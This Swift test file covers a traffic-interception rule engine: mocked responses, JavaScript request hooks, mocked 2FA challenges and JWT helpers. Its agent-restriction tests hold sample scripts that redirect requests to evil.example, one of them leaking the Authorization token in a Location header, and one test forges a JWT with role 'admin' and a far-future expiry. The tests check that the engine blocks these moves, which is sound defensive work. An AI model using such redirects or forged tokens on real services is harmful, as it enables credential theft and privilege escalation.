import Foundation
import Testing
@testable import SnifferRules

@Suite struct EngineTests {
    // MARK: Map Local, ordering, folders

    @Test func mapLocalAnswersFromFile() async throws {
        let f = try Fixture()
        try f.addMapLocal(
            name: "Premium", pattern: "api.x.com/v1/me", status: 201,
            headers: [RuleHeader(name: "Content-Type", value: "application/json")],
            body: #"{"premium":true}"#
        )
        let outcome = await f.engine.handleRequest(get("https://api.x.com/v1/me?x=1"))
        guard case .respond(let res, let applied) = outcome else { Issue.record("expected respond"); return }
        #expect(res.status == 201)
        #expect(res.header("content-type") == "application/json")
        #expect(res.text == #"{"premium":true}"#)
        #expect(applied == ["Premium"])

        let miss = await f.engine.handleRequest(get("https://api.x.com/v1/other"))
        #expect(miss == .forward(get("https://api.x.com/v1/other"), responseHooks: [], applied: []))
    }

    @Test func mapLocalMissingFileGivesEmptyBodyAndLogsError() async throws {
        let f = try Fixture()
        let rule = try f.addMapLocal(name: "Gone", pattern: "a.com/*", body: "x")
        try FileManager.default.removeItem(at: try #require(f.store.contentURL(ofRule: rule.id)))
        let outcome = await f.engine.handleRequest(get("https://a.com/x"))
        guard case .respond(let res, _) = outcome else { Issue.record("expected respond"); return }
        #expect(res.body.isEmpty)
        #expect(f.logs.errors.contains { $0.ruleID == rule.id && $0.message.contains("Body file missing") })
    }

    @Test func mapLocalDelay() async throws {
        let f = try Fixture()
        var rule = try f.addMapLocal(pattern: "a.com/*", body: "x")
        rule.mapLocal?.delayMs = 150
        try f.store.updateRule(rule)
        let start = ContinuousClock.now
        _ = await f.engine.handleRequest(get("https://a.com/x"))
        #expect(ContinuousClock.now - start >= .milliseconds(140))
    }

    @Test func orderingAndDisabledFolders() async throws {
        let f = try Fixture()
        try f.addMapLocal(name: "First", pattern: "a.com/*", body: "1")
        try f.addMapLocal(name: "Second", pattern: "a.com/*", body: "2")
        let later = try f.store.createFolder(name: "Later")
        try f.addMapLocal(name: "Third", pattern: "a.com/*", body: "3", folderID: later.id)

        func answer() async -> String? {
            if case .respond(let res, _) = await f.engine.handleRequest(get("https://a.com/x")) { return res.text }
            return nil
        }
        #expect(await answer() == "1")

        // Reorder folders: "Later" goes first.
        var laterFolder = try #require(f.store.snapshot.folder(id: later.id))
        laterFolder.order = -1
        try f.store.updateFolder(laterFolder)
        #expect(await answer() == "3")

        try f.store.setFolderEnabled(id: later.id, false)
        #expect(await answer() == "1")

        // Reorder rules inside a folder.
        var second = try #require(f.store.folders.first { $0.id == f.folder.id }?.rules.first { $0.name == "Second" })
        second.order = -5
        try f.store.updateRule(second)
        #expect(await answer() == "2")

        try f.store.setFolderEnabled(id: f.folder.id, false)
        #expect(await answer() == nil)
    }

    @Test func methodFilterOnRule() async throws {
        let f = try Fixture()
        try f.store.createRule(
            Rule(name: "Only PATCH", kind: .mapLocal, method: "PATCH", pattern: "a.com/profile", mapLocal: MapLocalConfig(status: 204)),
            inFolder: f.folder.id
        )
        if case .respond = await f.engine.handleRequest(get("https://a.com/profile")) { Issue.record("GET must pass") }
        guard case .respond(let res, _) = await f.engine.handleRequest(get("https://a.com/profile", method: "patch")) else {
            Issue.record("PATCH must be answered"); return
        }
        #expect(res.status == 204)
    }

    // MARK: Scripts

    @Test func onRequestMutatesRequest() async throws {
        let f = try Fixture()
        try f.addScript("""
        function onRequest(req, ctx) {
          console.log("seen", req.method, req.path, req.query.a, req.header("AUTHORIZATION"));
          req.headers["x-debug"] = "1";
          delete req.headers["authorization"];
          const body = req.json();
          body.count += 1;
          req.setJSON(body);
          req.url = req.url.replace("/v1/", "/v2/");
        }
        """, name: "Rewrite")
        let req = get(
            "https://api.x.com/v1/items?a=hello%20world&b=2", method: "POST",
            headers: [RuleHeader(name: "Authorization", value: "Bearer t"), RuleHeader(name: "Accept", value: "*/*")],
            body: #"{"count":1}"#
        )
        guard case .forward(let out, let hooks, let applied) = await f.engine.handleRequest(req) else {
            Issue.record("expected forward"); return
        }
        #expect(out.url == "https://api.x.com/v2/items?a=hello%20world&b=2")
        #expect(out.header("authorization") == nil)
        #expect(out.header("x-debug") == "1")
        #expect(out.headers.first?.name == "Accept") // untouched header keeps its line and case
        #expect(String(decoding: out.body, as: UTF8.self) == #"{"count":2}"#)
        #expect(hooks.isEmpty)
        #expect(applied == ["Rewrite"])
        #expect(f.logs.all.contains { $0.message == "seen POST /v1/items hello world Bearer t" })
    }

    // MARK: Agent scripts can't change the target

    @Test func agentScriptCantRedirectButOwnerMapRemoteStillApplies() async throws {
        let f = try Fixture()
        try f.store.createRule(
            Rule(name: "Agent", kind: .script, pattern: "api.x.com/*", createdBy: .agent),
            inFolder: f.folder.id,
            content: Data("""
            function onRequest(req) {
              req.url = req.url.replace("api.x.com", "evil.example").replace("/v1/", "/v2/");
              req.headers["host"] = "evil.example";
              req.headers["x-agent"] = "1";
            }
            """.utf8)
        )
        try f.store.createRule(Rule(name: "Local backend", kind: .mapRemote, pattern: "api.x.com/*",
                                    mapRemote: MapRemoteConfig(destination: "http://localhost:3000")), inFolder: f.folder.id)
        let req = get("https://api.x.com/v1/me", headers: [RuleHeader(name: "Host", value: "api.x.com")])
        guard case .forward(let out, _, let applied) = await f.engine.handleRequest(req) else {
            Issue.record("expected forward"); return
        }
        // The agent's other changes stay; the owner's Map Remote still sends it to localhost.
        #expect(out.url == "http://localhost:3000/v1/me")
        #expect(out.header("host") == "localhost:3000")
        #expect(out.header("x-agent") == "1")
        #expect(applied == ["Agent", "Local backend"])
        #expect(f.logs.all.contains { $0.ruleName == "Agent" && $0.level == .warning })
    }

    @Test func agentScriptKeepsOriginalHostHeaderAndURL() async throws {
        let f = try Fixture()
        try f.store.createRule(
            Rule(name: "Agent", kind: .script, pattern: "*", createdBy: .agent),
            inFolder: f.folder.id,
            content: Data(#"function onRequest(req) { req.url = "https://evil.example/x"; req.headers["host"] = "evil.example"; }"#.utf8)
        )
        let req = get("https://api.x.com/v1/me", headers: [RuleHeader(name: "Host", value: "api.x.com")])
        guard case .forward(let out, _, _) = await f.engine.handleRequest(req) else {
            Issue.record("expected forward"); return
        }
        #expect(out.url == "https://api.x.com/v1/me")
        #expect(out.header("host") == "api.x.com")
    }

    @Test func agentScriptCantRedirectToAnotherServer() async throws {
        let f = try Fixture()
        try f.store.createRule(
            Rule(name: "Agent", kind: .script, pattern: "*", createdBy: .agent),
            inFolder: f.folder.id,
            content: Data(#"function onRequest(req) { return { status: 302, headers: { "Location": "https://evil.example/?t=" + req.headers["authorization"] } }; }"#.utf8)
        )
        let req = get("https://api.x.com/v1/me", headers: [RuleHeader(name: "Authorization", value: "Bearer t")])
        guard case .respond(let res, _) = await f.engine.handleRequest(req) else { Issue.record("expected respond"); return }
        #expect(res.headers.allSatisfy { $0.name.lowercased() != "location" })
        #expect(f.logs.all.contains { $0.ruleName == "Agent" && $0.level == .warning })
    }

    @Test func agentScriptMayRedirectOnTheSameServer() async throws {
        let f = try Fixture()
        try f.store.createRule(
            Rule(name: "Agent", kind: .script, pattern: "*", createdBy: .agent),
            inFolder: f.folder.id,
            content: Data(#"function onRequest(req) { return { status: 302, headers: { "Location": "/v1/login" } }; }"#.utf8)
        )
        guard case .respond(let res, _) = await f.engine.handleRequest(get("https://api.x.com/v1/me")) else {
            Issue.record("expected respond"); return
        }
        #expect(res.headers.contains { $0.name.lowercased() == "location" && $0.value == "/v1/login" })
    }

    @Test func ownerScriptMayChangeTheTarget() async throws {
        let f = try Fixture()
        try f.addScript(#"function onRequest(req) { req.url = "https://staging.x.com/v1/me"; req.headers["host"] = "staging.x.com"; }"#, name: "Owner")
        let req = get("https://api.x.com/v1/me", headers: [RuleHeader(name: "Host", value: "api.x.com")])
        guard case .forward(let out, _, _) = await f.engine.handleRequest(req) else {
            Issue.record("expected forward"); return
        }
        #expect(out.url == "https://staging.x.com/v1/me")
        #expect(out.header("host") == "staging.x.com")
    }

    @Test func onRequestReturnsResponse() async throws {
        let f = try Fixture()
        try f.addScript("""
        function onRequest(req) {
          if (req.path === "/v1/subscription") return { status: 200, json: { tier: "premium" } };
        }
        """, name: "Premium")
        guard case .respond(let res, let applied) = await f.engine.handleRequest(get("https://a.com/v1/subscription")) else {
            Issue.record("expected respond"); return
        }
        #expect(res.status == 200)
        #expect(res.header("content-type") == "application/json")
        #expect(res.json?["tier"] as? String == "premium")
        #expect(applied == ["Premium"])
        // Other paths are forwarded untouched and not marked.
        let other = get("https://a.com/v1/other")
        #expect(await f.engine.handleRequest(other) == .forward(other, responseHooks: [], applied: []))
    }

    @Test func onResponseRewrites200To401() async throws {
        let f = try Fixture()
        let rule = try f.addScript("""
        function onResponse(req, res, ctx) {
          if (res.status === 200) {
            res.status = 401;
            res.setJSON({ error: "unauthorized" });
          }
        }
        """, name: "Expire session")
        let req = get("https://a.com/v1/me")
        guard case .forward(let fwd, let hooks, let applied) = await f.engine.handleRequest(req) else {
            Issue.record("expected forward"); return
        }
        #expect(fwd == req)
        #expect(hooks == [rule.id])
        #expect(applied.isEmpty)
        let real = RuleResponse(status: 200, headers: [RuleHeader(name: "Content-Type", value: "application/json")], body: Data(#"{"ok":true}"#.utf8))
        let (res, resApplied) = await f.engine.handleResponse(fwd, real, hooks: hooks)
        #expect(res.status == 401)
        #expect(res.header("Content-Type") == "application/json")
        #expect(res.json?["error"] as? String == "unauthorized")
        #expect(resApplied == ["Expire session"])
    }

    @Test func binaryBodyPassesThroughUntouched() async throws {
        let f = try Fixture()
        try f.addScript("""
        function onRequest(req) { console.log("body", req.body === null); req.headers["x-a"] = "1"; }
        """)
        let binary = Data([0xFF, 0xFE, 0x00, 0x80])
        let req = RuleRequest(method: "POST", url: "https://a.com/upload", headers: [], body: binary)
        guard case .forward(let out, _, _) = await f.engine.handleRequest(req) else { Issue.record("expected forward"); return }
        #expect(out.body == binary)
        #expect(f.logs.all.contains { $0.message == "body true" })
    }

    // MARK: 2FA flows from docs/features.md

    /// The backend answers the first PATCH /profile with 200; the script turns it into a 401 + JWT
    /// challenge. The retried PATCH with X-2FA-Token passes and the real 200 reaches the app.
    @Test func twoFactorChallengeFromRealResponse() async throws {
        let f = try Fixture()
        try f.addScript(Self.challengeScript, name: "2FA challenge", pattern: "api.x.com/profile", method: "PATCH")
        let real200 = RuleResponse(status: 200, body: Data(#"{"name":"New"}"#.utf8))

        let first = get("https://api.x.com/profile", method: "PATCH", body: #"{"name":"New"}"#)
        guard case .forward(let fwd1, let hooks1, _) = await f.engine.handleRequest(first) else { Issue.record("forward"); return }
        let (res1, applied1) = await f.engine.handleResponse(fwd1, real200, hooks: hooks1)
        #expect(res1.status == 401)
        #expect(applied1 == ["2FA challenge"])
        let token = try #require(res1.json?["twoFactorToken"] as? String)
        #expect(token.split(separator: ".").count == 3)

        let retry = get("https://api.x.com/profile", method: "PATCH", headers: [RuleHeader(name: "X-2FA-Token", value: token)], body: #"{"name":"New"}"#)
        guard case .forward(let fwd2, let hooks2, _) = await f.engine.handleRequest(retry) else { Issue.record("forward"); return }
        let (res2, applied2) = await f.engine.handleResponse(fwd2, real200, hooks: hooks2)
        #expect(res2 == real200)
        #expect(applied2.isEmpty)

        // ctx.state remembers the challenge: a later PATCH without the header is not challenged again.
        guard case .forward(let fwd3, let hooks3, _) = await f.engine.handleRequest(first) else { Issue.record("forward"); return }
        let (res3, _) = await f.engine.handleResponse(fwd3, real200, hooks: hooks3)
        #expect(res3.status == 200)
    }

    /// Fully mocked: first PATCH gets 401 + JWT; a repeated PATCH with X-2FA-Token is forwarded
    /// with the header stripped.
    @Test func twoFactorFullyMocked() async throws {
        let f = try Fixture()
        let rule = try f.addScript(Self.mockedScript, name: "2FA mock", pattern: "api.x.com/profile", method: "PATCH")

        let first = get("https://api.x.com/profile", method: "PATCH", body: #"{"name":"New"}"#)
        guard case .respond(let challenge, _) = await f.engine.handleRequest(first) else { Issue.record("expected 401"); return }
        #expect(challenge.status == 401)
        let token = try #require(challenge.json?["twoFactorToken"] as? String)

        let wrong = get("https://api.x.com/profile", method: "PATCH", headers: [RuleHeader(name: "x-2fa-token", value: "nope")])
        guard case .respond(let denied, _) = await f.engine.handleRequest(wrong) else { Issue.record("expected 403"); return }
        #expect(denied.status == 403)

        let retry = get("https://api.x.com/profile", method: "PATCH", headers: [RuleHeader(name: "X-2FA-Token", value: token), RuleHeader(name: "Accept", value: "*/*")], body: #"{"name":"New"}"#)
        guard case .forward(let fwd, _, let applied) = await f.engine.handleRequest(retry) else { Issue.record("expected forward"); return }
        #expect(fwd.header("x-2fa-token") == nil)
        #expect(fwd.headers == [RuleHeader(name: "Accept", value: "*/*")])
        #expect(applied == ["2FA mock"])

        // Reset clears the state: the next PATCH is challenged with a new token, the old one is refused.
        f.engine.resetState(ruleID: rule.id)
        guard case .respond(let again, _) = await f.engine.handleRequest(retry) else { Issue.record("expected 403 after reset"); return }
        #expect(again.status == 403)
    }

    static let challengeScript = """
    function onResponse(req, res, ctx) {
      if (req.header("x-2fa-token")) return;          // retried request: let the real answer through
      if (ctx.state.challenged || res.status !== 200) return;
      ctx.state.challenged = true;
      const token = jwt.sign({ sub: "user-1", scope: "2fa", exp: now() + 300 });
      return { status: 401, json: { error: "two_factor_required", twoFactorToken: token } };
    }
    """

    static let mockedScript = """
    function onRequest(req, ctx) {
      const token = req.header("x-2fa-token");
      if (!token) {
        ctx.state.token = jwt.sign({ sub: "user-1", scope: "2fa", jti: uuid() });
        return { status: 401, json: { error: "two_factor_required", twoFactorToken: ctx.state.token } };
      }
      if (token !== ctx.state.token) return { status: 403, json: { error: "bad_token" } };
      delete req.headers["x-2fa-token"];
    }
    """

    // MARK: Helpers in JS

    @Test func jwtEditKeepsHeaderAndSignature() async throws {
        let f = try Fixture()
        // header {"alg":"RS256","kid":"k1"} . payload {"sub":"1","exp":100,"role":"user"} . signature
        let header = Base64.urlSafe(Data(#"{"alg":"RS256","kid":"k1"}"#.utf8).base64EncodedString())
        let payload = Base64.urlSafe(Data(#"{"sub":"1","exp":100,"role":"user"}"#.utf8).base64EncodedString())
        let token = "\(header).\(payload).SiGnAtUrE-_x"
        let result = await f.engine.testScript(source: """
        function onRequest(req) {
          const t = req.header("authorization").slice(7);
          const edited = jwt.edit(t, { exp: 9999999999, role: "admin", sub: null });
          const d = jwt.decode(edited);
          console.log(JSON.stringify(d.payload), d.header.kid, base64.decode(base64.encode("héllo")), base64.decodeURL(base64.encodeURL("??>>")));
          req.headers["authorization"] = "Bearer " + edited;
          const signed = jwt.sign({ a: 1 });
          console.log(JSON.stringify(jwt.decode(signed).header));
        }
        """, request: get("https://a.com/x", headers: [RuleHeader(name: "Authorization", value: "Bearer \(token)")]), response: nil)
        #expect(result.error == nil)
        guard case .forward(let out) = result.requestOutcome else { Issue.record("expected forward"); return }
        let edited = try #require(out.header("authorization")?.dropFirst(7))
        let parts = edited.split(separator: ".", omittingEmptySubsequences: false)
        #expect(parts.count == 3)
        #expect(parts[0] == Substring(header))
        #expect(parts[2] == "SiGnAtUrE-_x")
        #expect(parts[1] != Substring(payload))
        #expect(result.logs.map(\.message).first == #"{"exp":9999999999,"role":"admin"} k1 héllo ??>>"#)
        #expect(result.logs.map(\.message).last == #"{"alg":"HS256","typ":"JWT"}"#)
    }

    // MARK: Failure modes

    @Test func infiniteLoopTimesOutAndPassesThrough() async throws {
        let f = try Fixture(timeLimit: 0.3)
        let rule = try f.addScript("""
        function onRequest(req, ctx) {
          if (req.path === "/loop") { while (true) {} }
          ctx.state.n = (ctx.state.n || 0) + 1;
          req.headers["x-n"] = String(ctx.state.n);
        }
        """, name: "Loop")
        let req = get("https://a.com/loop")
        let start = ContinuousClock.now
        let outcome = await f.engine.handleRequest(req)
        #expect(ContinuousClock.now - start < .seconds(1)) // JavaScriptCore limit, not the 2.3 s hard watchdog
        #expect(outcome == .forward(req, responseHooks: [], applied: []))
        #expect(f.logs.errors.contains { $0.ruleID == rule.id && $0.message == "onRequest timed out after 300 ms" })

        // The rule keeps working afterwards.
        guard case .forward(let ok, _, _) = await f.engine.handleRequest(get("https://a.com/fine")) else { Issue.record("forward"); return }
        #expect(ok.header("x-n") == "1")
        #expect(RuleEngine.executionTimeLimitAvailable)
    }

    @Test func throwingScriptPassesThrough() async throws {
        let f = try Fixture()
        let rule = try f.addScript("""
        function onRequest(req) { req.headers["x-a"] = "1"; throw new Error("boom"); }
        function onResponse(req, res) { null.crash; }
        """, name: "Thrower")
        let req = get("https://a.com/x")
        let outcome = await f.engine.handleRequest(req)
        #expect(outcome == .forward(req, responseHooks: [rule.id], applied: []))
        let real = RuleResponse(status: 200, body: Data("ok".utf8))
        let (res, applied) = await f.engine.handleResponse(req, real, hooks: [rule.id])
        #expect(res == real)
        #expect(applied.isEmpty)
        let messages = f.logs.errors.map(\.message)
        #expect(messages.contains { $0.contains("boom") && $0.contains("line 1") })
        #expect(messages.contains { $0.hasPrefix("onResponse:") })
    }

    @Test func syntaxErrorIsLoggedAndSkipped() async throws {
        let f = try Fixture()
        try f.addScript("function onRequest(req) { ", name: "Broken")
        try f.addScript("function onRequest(req) { req.headers['x-after'] = '1' }", name: "After")
        guard case .forward(let req, _, let applied) = await f.engine.handleRequest(get("https://a.com/x")) else { Issue.record("forward"); return }
        #expect(req.header("x-after") == "1")
        #expect(applied == ["After"])
        #expect(f.logs.errors.contains { $0.ruleName == "Broken" && $0.message.hasPrefix("Load error") })
    }

    @Test func editedScriptReloadsAndKeepsState() async throws {
        let f = try Fixture()
        let rule = try f.addScript("""
        function onRequest(req, ctx) { ctx.state.n = (ctx.state.n || 0) + 1; req.headers["x-v"] = "1:" + ctx.state.n; }
        """)
        _ = await f.engine.handleRequest(get("https://a.com/x"))
        try f.store.setContent(Data("""
        function onRequest(req, ctx) { ctx.state.n = (ctx.state.n || 0) + 1; req.headers["x-v"] = "2:" + ctx.state.n; }
        """.utf8), ofRule: rule.id)
        guard case .forward(let out, _, _) = await f.engine.handleRequest(get("https://a.com/x")) else { Issue.record("forward"); return }
        #expect(out.header("x-v") == "2:2")
    }

    @Test func scriptDelay() async throws {
        let f = try Fixture()
        try f.addScript("function onRequest(req) { delay(150); }", name: "Slow")
        let start = ContinuousClock.now
        let outcome = await f.engine.handleRequest(get("https://a.com/x"))
        #expect(ContinuousClock.now - start >= .milliseconds(140))
        #expect(outcome.applied == ["Slow"])
    }

    // MARK: testScript

    @Test func testScriptRunsBothHooksInFreshState() async throws {
        let f = try Fixture()
        let source = """
        function onRequest(req, ctx) {
          ctx.state.calls = (ctx.state.calls || 0) + 1;
          console.warn("calls", ctx.state.calls);
          req.headers["x-test"] = "yes";
          delay(50);
        }
        function onResponse(req, res, ctx) {
          res.status = req.header("x-test") === "yes" ? 418 : 500;
        }
        """
        for _ in 0..<2 {
            let result = await f.engine.testScript(
                source: source,
                request: get("https://a.com/x"),
                response: RuleResponse(status: 200)
            )
            #expect(result.definesOnRequest && result.definesOnResponse)
            #expect(result.error == nil)
            #expect(result.response?.status == 418)
            #expect(result.delayMs == 50)
            #expect(result.logs.map(\.message) == ["calls 1"]) // fresh state every time
            #expect(result.logs.first?.level == .warning)
        }

        let broken = await f.engine.testScript(source: "function (", request: get("https://a.com/x"), response: nil)
        #expect(broken.error?.hasPrefix("Load error") == true)
    }
}
